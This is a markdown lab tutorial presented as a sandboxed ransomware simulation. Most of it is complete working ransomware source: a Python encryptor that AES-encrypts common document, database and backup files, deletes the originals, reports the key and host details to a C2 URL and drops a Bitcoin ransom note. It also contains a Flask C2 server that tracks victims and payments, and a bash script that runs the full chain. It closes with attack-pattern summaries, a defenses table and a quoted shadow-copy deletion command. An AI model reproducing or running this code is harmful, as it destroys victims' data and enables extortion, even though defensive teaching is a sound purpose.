# Ransomware Simulation — Lab

## Overview

Understand ransomware end-to-end: file encryption, key generation, C2 communication, and decryption. All on your **own files in a sandboxed directory**.

**WARNING: Never run outside a dedicated VM or sandbox. This WILL encrypt files.**

---

## 1. The Encryptor

### Full file encryptor (Python)

```python
#!/usr/bin/env python3
# encryptor.py — Educational ransomware simulation
import os
import sys
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
import base64
import json
import platform
import uuid
import datetime

TARGET_DIR = sys.argv[1] if len(sys.argv) > 1 else "./test_files"
C2_URL = "http://YOUR_C2:8080"
EXTENSIONS = [".txt", ".doc", ".docx", ".pdf", ".jpg", ".png",
              ".xls", ".xlsx", ".ppt", ".pptx", ".zip", ".rar",
              ".sql", ".db", ".sqlite", ".mdb", ".bak", ".conf"]

def generate_key():
    key = get_random_bytes(32)  # AES-256
    iv = get_random_bytes(16)   # CBC mode IV
    return key, iv

def encrypt_file(filepath, key, iv):
    try:
        with open(filepath, "rb") as f:
            plaintext = f.read()

        cipher = AES.new(key, AES.MODE_CBC, iv)

        # PKCS7 padding
        pad_len = 16 - (len(plaintext) % 16)
        plaintext += bytes([pad_len] * pad_len)

        ciphertext = cipher.encrypt(plaintext)

        with open(filepath + ".encrypted", "wb") as f:
            f.write(ciphertext)

        os.remove(filepath)
        return True
    except Exception as e:
        return False

def encrypt_directory(target_dir, key, iv):
    encrypted_count = 0
    skipped_dirs = {"/proc", "/sys", "/dev", "/run", "/boot", "/snap"}
    for root, dirs, files in os.walk(target_dir):
        if any(skip in root for skip in skipped_dirs):
            continue
        for file in files:
            if any(file.endswith(ext) for ext in EXTENSIONS):
                filepath = os.path.join(root, file)
                if encrypt_file(filepath, key, iv):
                    encrypted_count += 1
                    print(f"[+] Encrypted: {filepath}")
    return encrypted_count

def get_system_info():
    user_id = str(uuid.uuid4())
    return {
        "user_id": user_id,
        "hostname": platform.node(),
        "user": os.getenv("USER", "unknown"),
        "os": f"{platform.system()} {platform.release()}",
        "arch": platform.machine(),
        "cwd": os.getcwd(),
    }

def send_to_c2(key, iv, system_info):
    key_b64 = base64.b64encode(key + iv).decode()
    payload = {
        "key": key_b64,
        "system": system_info,
        "timestamp": str(datetime.datetime.now())
    }
    try:
        import requests
        r = requests.post(f"{C2_URL}/ransom/report", json=payload, timeout=10)
        return r.status_code == 200
    except ImportError:
        with open("/tmp/.key_backup", "wb") as f:
            f.write(key + iv)
        return False
    except Exception:
        with open("/tmp/.key_backup", "wb") as f:
            f.write(key + iv)
        return False

def drop_ransom_note(target_dir, user_id):
    note = f"""
====================================
YOUR FILES HAVE BEEN ENCRYPTED
====================================

All your documents, photos, databases and other important files
have been encrypted with AES-256-CBC.

To recover your files, send 0.1 BTC to:
bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx

After payment, contact us with your unique ID.

Your ID: {user_id}

Do NOT attempt to decrypt files yourself.
Do NOT contact law enforcement.

THIS IS A SIMULATION — no real BTC required.
====================================
"""
    with open(os.path.join(target_dir, "README_RANSOM.txt"), "w") as f:
        f.write(note)

if __name__ == "__main__":
    print("[*] Generating encryption key...")
    key, iv = generate_key()

    print(f"[*] Encrypting files in: {TARGET_DIR}")
    count = encrypt_directory(TARGET_DIR, key, iv)
    print(f"[*] Encrypted {count} files")

    print("[*] Collecting system information...")
    info = get_system_info()

    print("[*] Sending key to C2...")
    sent = send_to_c2(key, iv, info)
    print(f"[*] Key sent: {sent}")

    print("[*] Dropping ransom note...")
    drop_ransom_note(TARGET_DIR, info["user_id"])

    print("[+] Done.")
```

---

## 2. The Decryptor

```python
#!/usr/bin/env python3
# decryptor.py — Recover files encrypted by the simulation
import os
import sys
import base64
from Crypto.Cipher import AES

TARGET_DIR = sys.argv[1] if len(sys.argv) > 1 else "./test_files"
KEY_FILE = sys.argv[2] if len(sys.argv) > 2 else "/tmp/.key_backup"

def decrypt_file(filepath, key, iv):
    try:
        with open(filepath, "rb") as f:
            ciphertext = f.read()

        cipher = AES.new(key, AES.MODE_CBC, iv)
        plaintext = cipher.decrypt(ciphertext)

        # Remove PKCS7 padding
        pad_len = plaintext[-1]
        if pad_len > 16 or pad_len == 0:
            raise ValueError("Invalid padding")
        plaintext = plaintext[:-pad_len]

        original_path = filepath.replace(".encrypted", "")
        with open(original_path, "wb") as f:
            f.write(plaintext)

        os.remove(filepath)
        return True
    except Exception as e:
        return False

def decrypt_directory(target_dir, key, iv):
    decrypted = 0
    for root, dirs, files in os.walk(target_dir):
        for file in files:
            if file.endswith(".encrypted"):
                filepath = os.path.join(root, file)
                if decrypt_file(filepath, key, iv):
                    decrypted += 1
                    print(f"[+] Decrypted: {filepath}")
    return decrypted

def load_key(key_file):
    with open(key_file, "rb") as f:
        data = f.read()
    return data[:32], data[32:48]

if __name__ == "__main__":
    if os.path.exists(KEY_FILE):
        key, iv = load_key(KEY_FILE)
        print(f"[*] Loaded key from {KEY_FILE}")
    else:
        print("[-] Key file not found. Enter key manually:")
        key_b64 = input("Key (base64): ")
        data = base64.b64decode(key_b64)
        key, iv = data[:32], data[32:48]

    print(f"[*] Decrypting files in: {TARGET_DIR}")
    count = decrypt_directory(TARGET_DIR, key, iv)
    print(f"[+] Decrypted {count} files")

    # Clean up ransom note
    note_path = os.path.join(TARGET_DIR, "README_RANSOM.txt")
    if os.path.exists(note_path):
        os.remove(note_path)
        print("[+] Removed ransom note")
```

---

## 3. The C2 Server (Key Collection)

```python
#!/usr/bin/env python3
# c2_ransom.py — Ransomware C2 key server
from flask import Flask, request, jsonify
import sqlite3
import os

app = Flask(__name__)
DB = "ransom_c2.db"

def init_db():
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("""CREATE TABLE IF NOT EXISTS victims (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id TEXT UNIQUE,
        hostname TEXT,
        user TEXT,
        os TEXT,
        arch TEXT,
        key_b64 TEXT,
        reported_at TEXT,
        paid INTEGER DEFAULT 0
    )""")
    conn.commit()
    conn.close()

init_db()

@app.route("/ransom/report", methods=["POST"])
def report():
    data = request.json
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("""INSERT OR REPLACE INTO victims
        (user_id, hostname, user, os, arch, key_b64, reported_at)
        VALUES (?, ?, ?, ?, ?, ?, ?)""",
        (data["system"]["user_id"], data["system"]["hostname"],
         data["system"]["user"], data["system"]["os"],
         data["system"]["arch"], data["key"], data["timestamp"]))
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})

@app.route("/admin/victims", methods=["GET"])
def list_victims():
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("SELECT user_id, hostname, user, os, reported_at, paid FROM victims")
    victims = c.fetchall()
    conn.close()
    return jsonify({"victims": [{
        "user_id": v[0], "hostname": v[1], "user": v[2],
        "os": v[3], "reported_at": v[4], "paid": bool(v[5])
    } for v in victims]})

@app.route("/admin/decrypt_key/<user_id>", methods=["GET"])
def get_key(user_id):
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("SELECT key_b64 FROM victims WHERE user_id=?", (user_id,))
    row = c.fetchone()
    conn.close()
    if row:
        return jsonify({"key": row[0]})
    return jsonify({"error": "not found"}), 404

@app.route("/admin/mark_paid/<user_id>", methods=["POST"])
def mark_paid(user_id):
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("UPDATE victims SET paid=1 WHERE user_id=?", (user_id,))
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})

@app.route("/admin/stats", methods=["GET"])
def stats():
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("SELECT COUNT(*), SUM(CASE WHEN paid=1 THEN 1 ELSE 0 END) FROM victims")
    total, paid = c.fetchone()
    conn.close()
    return jsonify({"total_victims": total, "paid": paid})

if __name__ == "__main__":
    print("[*] C2 Server starting on http://0.0.0.0:8080")
    print("    Routes:")
    print("    POST /ransom/report          — Victim key submission")
    print("    GET  /admin/victims          — List all victims")
    print("    GET  /admin/decrypt_key/<id> — Get decryption key")
    print("    POST /admin/mark_paid/<id>   — Mark victim as paid")
    print("    GET  /admin/stats            — Victim statistics")
    app.run(host="0.0.0.0", port=8080, debug=False)
```

---

## 4. Ransomware Kill Chain Lab

```bash
#!/bin/bash
# ransomware_lab.sh — End-to-end ransomware simulation

echo "========================================="
echo "Ransomware Simulation Lab"
echo "========================================="
echo "WARNING: Only run in sandboxed directory!"
echo ""

SANDBOX="/tmp/ransom_sandbox_$$"
mkdir -p "$SANDBOX"/{docs,photos,databases,spreadsheets,backups}

# 1. Create realistic test files
echo "[*] Creating test files..."

# Documents with content
for i in $(seq 1 10); do
    cat > "$SANDBOX/docs/report_$i.txt" << DOCEOF
CONFIDENTIAL — Internal Report #$i
Date: $(date)
Author: John Smith
Department: Engineering

Q3 Financial Summary:
Revenue: \$$(( RANDOM % 1000000 + 500000 ))
Expenses: \$$(( RANDOM % 500000 + 200000 ))
Profit: \$$(( RANDOM % 500000 + 100000 ))

Key Customers:
- Acme Corp
- Globex Inc
- Initech

Action Items:
1. Complete security audit by end of month
2. Upgrade server infrastructure
3. Review vendor contracts
DOCEOF
done

# Simulated database dumps
for i in $(seq 1 3); do
    cat > "$SANDBOX/databases/schema_$i.sql" << SQLEOF
-- Database dump $(date)
-- Server: db-prod-0$i
CREATE TABLE users (
    id INTEGER PRIMARY KEY,
    username VARCHAR(50),
    email VARCHAR(100),
    password_hash VARCHAR(64),
    is_admin BOOLEAN
);
INSERT INTO users VALUES (1, 'admin', 'admin@corp.com', '\$2a\$10\$xyz', 1);
INSERT INTO users VALUES (2, 'jsmith', 'john@corp.com', '\$2a\$10\$abc', 0);
INSERT INTO users VALUES (3, 'bjones', 'bob@corp.com', '\$2a\$10\$def', 0);
SQLEOF
done

# Spreadsheets
for i in $(seq 1 4); do
    echo "Name,Department,Salary,Start Date" > "$SANDBOX/spreadsheets/employees_$i.csv"
    echo "Alice,Engineering,120000,2020-03-15" >> "$SANDBOX/spreadsheets/employees_$i.csv"
    echo "Bob,Sales,95000,2019-07-22" >> "$SANDBOX/spreadsheets/employees_$i.csv"
    echo "Carol,Marketing,105000,2021-01-10" >> "$SANDBOX/spreadsheets/employees_$i.csv"
done

# Photos (simulated)
for i in $(seq 1 5); do
    python3 -c "
from PIL import Image
import random
img = Image.new('RGB', (200, 150), color=(random.randint(0,255), random.randint(0,255), random.randint(0,255)))
img.save('$SANDBOX/photos/photo_$i.png')
" 2>/dev/null || dd if=/dev/urandom of="$SANDBOX/photos/photo_$i.jpg" bs=1024 count=4 2>/dev/null
done

TOTAL_FILES=$(find "$SANDBOX" -type f | wc -l)
echo "[*] Created $TOTAL_FILES test files"

# 2. Start C2 server
echo ""
echo "[*] Starting C2 server on port 8081..."
python3 c2_ransom.py &
C2_PID=$!
sleep 2
C2_URL="http://localhost:8081"

# 3. Run encryptor
echo ""
echo "[*] Running encryptor on $SANDBOX..."
python3 -c "
import sys
sys.path.insert(0, '.')
from encryptor import *
import requests

key, iv = generate_key()
count = encrypt_directory('$SANDBOX', key, iv)
print(f'[*] Encrypted {count} files')

info = get_system_info()
print(f'[*] System: {info[\"hostname\"]} ({info[\"os\"]})')

# Send to C2
key_b64 = base64.b64encode(key + iv).decode()
try:
    r = requests.post('$C2_URL/ransom/report', json={
        'key': key_b64,
        'system': info,
        'timestamp': str(datetime.datetime.now())
    }, timeout=5)
    print(f'[*] Key sent to C2: {r.status_code == 200}')
except:
    with open('/tmp/.key_backup', 'wb') as f:
        f.write(key + iv)
    print('[*] Key saved locally (C2 unreachable)')

drop_ransom_note('$SANDBOX', info['user_id'])
print('[+] Simulation complete')
"

# 4. Check results
echo ""
echo "[*] Encrypted files:"
find "$SANDBOX" -name "*.encrypted" | wc -l

echo ""
echo "[*] Ransom note:"
cat "$SANDBOX/README_RANSOM.txt" 2>/dev/null | head -10

# 5. Check C2 database
echo ""
echo "[*] C2 victim list:"
curl -s "$C2_URL/admin/victims" 2>/dev/null | python3 -m json.tool 2>/dev/null || echo "  C2 not responding"

# 6. Retrieve key and decrypt
echo ""
echo "[*] Retrieving key and decrypting..."
USER_ID=$(curl -s "$C2_URL/admin/victims" 2>/dev/null | python3 -c "import sys,json; d=json.load(sys.stdin); print(d['victims'][0]['user_id'])" 2>/dev/null)

if [ -n "$USER_ID" ]; then
    KEY=$(curl -s "$C2_URL/admin/decrypt_key/$USER_ID" 2>/dev/null | python3 -c "import sys,json; print(json.load(sys.stdin)['key'])" 2>/dev/null)
    if [ -n "$KEY" ]; then
        python3 -c "
import base64
data = base64.b64decode('$KEY')
with open('/tmp/.key_backup', 'wb') as f:
    f.write(data)
print(f'[+] Key saved: {len(data)} bytes')
"
    fi
fi

if [ -f "/tmp/.key_backup" ]; then
    echo ""
    echo "[*] Decrypting files..."
    python3 decryptor.py "$SANDBOX" /tmp/.key_backup
    echo ""
    echo "[*] Remaining encrypted files:"
    find "$SANDBOX" -name "*.encrypted" | wc -l
fi

# 7. Cleanup
echo ""
echo "[*] Cleaning up..."
kill $C2_PID 2>/dev/null
rm -f ransom_c2.db /tmp/.key_backup
# Keep sandbox for inspection: echo "rm -rf $SANDBOX"

echo ""
echo "[+] Lab complete. Sandbox preserved at: $SANDBOX"
echo "    Remove with: rm -rf $SANDBOX"
```

---

## 5. Ransomware Variants (Reference)

### WannaCry-style — EternalBlue SMB propagation

```
Propagation: MS17-010 (EternalBlue) exploiting SMBv1
Encryption: AES-128-CBC with RSA-2048 key wrapping
Kill switch: Checks if a specific domain is registered
Notes: Used DoublePulsar backdoor for kernel payload deployment
```

### LockBit-style — Double extortion

```
1. Exfiltrate sensitive data to attacker servers
2. Encrypt files locally
3. Threaten to publish data if ransom not paid
Key features: Ransomware-as-a-Service (RaaS), fast encryption, Linux/ESXi variants
```

### Conti-style — Human-operated

```
1. Initial access via phishing or RDP brute force
2. Lateral movement using Cobalt Strike
3. Domain admin escalation
4. Deploy ransomware to all systems simultaneously
5. Encrypt network shares, backups, and local files
```

---

## 6. Ransomware Defense

| Defense | How it works |
|---|---|
| Regular backups (3-2-1 rule) | Restore without paying — 3 copies, 2 media, 1 offsite |
| Offline/immutable backups | Ransomware can't encrypt what it can't reach (tape, WORM) |
| Application allowlisting (AppLocker/WDAC) | Block unknown executables from running |
| EDR (CrowdStrike, SentinelOne) | Detect ransomware behavior patterns (mass file renames, shadow copy deletion) |
| Ransomware-specific decryptors | NoMoreRansom.org — free decryptors when keys are recovered |
| Network segmentation | Contain lateral spread — zero trust per segment |
| Least privilege | User accounts should not have write access to all shares |
| Disable SMBv1 | Prevent WannaCry-style EternalBlue propagation |
| Email filtering | Block phishing (the #1 initial access vector) |
| FSRM canary files | Windows File Server Resource Manager can detect mass encryption patterns |
| Air-gapped backups | Physically disconnected — last resort |

---

## Security Notes

- **Only run in a sandboxed VM** — this code WILL encrypt your files
- **Real ransomware** also: deletes volume shadow copies (`vssadmin delete shadows /all`), kills backup services, encrypts network shares, uses process injection
- **Never deploy** against real targets — this is for education only
- After this lab: verify your backup strategy works — test restoration!
